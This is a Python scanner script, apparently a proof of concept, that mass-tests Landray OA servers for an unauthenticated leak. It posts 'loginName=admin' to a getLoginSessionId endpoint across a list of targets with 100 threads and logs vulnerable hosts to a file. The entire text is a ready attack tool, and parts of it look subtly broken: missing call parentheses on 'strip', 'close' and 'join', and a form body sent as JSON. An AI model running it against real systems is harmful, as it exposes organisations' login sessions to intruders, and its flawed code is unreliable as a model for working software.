import argparse,sys,requests,time
from multiprocessing.dummy import Pool # 多线程的库
import urllib3
import warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def main():
    parse=argparse.ArgumentParser(description="蓝凌OA Basic存在未授权信息泄露")
    parse.add_argument('-u','--url',dest='url',type=str,help='please input your link')
    parse.add_argument('-f','--file',dest='file',type=str,help='plases input your file')
    arge=parse.parse_args()
    if arge.url and not arge.file:
        poc(arge.url)
    elif arge.file and not arge.url:
        url_list=[]
        with open(arge.file,'r',encoding='utf-8')as fp:
            for url in fp.readlines():
                url_list.append(url.strip)
        mp=Pool(100)
        mp.map(poc,url_list)
        mp.close
        mp.join
    else:
        print(f"Usage python {sys.argv[0]} -h")

def poc(target):
    link="/api/sys-authentication/loginService/getLoginSessionId.html"
    headers={
        "Pragma": "no-cache",
        "Cache-Control": "no-cache",
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
        "Connection": "close",
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": "15"
    }
    try:
        data="loginName=admin"
        res1 = requests.get(url=target,headers=headers,verify=False,timeout=5)
        if res1.status_code == 200:
            res2 = requests.post(url=target+link,headers=headers,json=data,verify=False,timeout=5)
        # print(res2_content["errorMessage"])
            if "tomcat" in res2.text:
                print(f"[+]该{target}存在信息泄露")
                # 写入到一个文件中
                with open('result.txt','a',encoding='utf-8') as f:
                    f.write(f"[+]该{target}存在信息泄露")
            else:
                print(f"[-]该{target}不存在信息泄露")
    except:
        print(f"该{target}存在问题，请手工测试")
# 函数入口
if __name__ == "__main__":
    main()
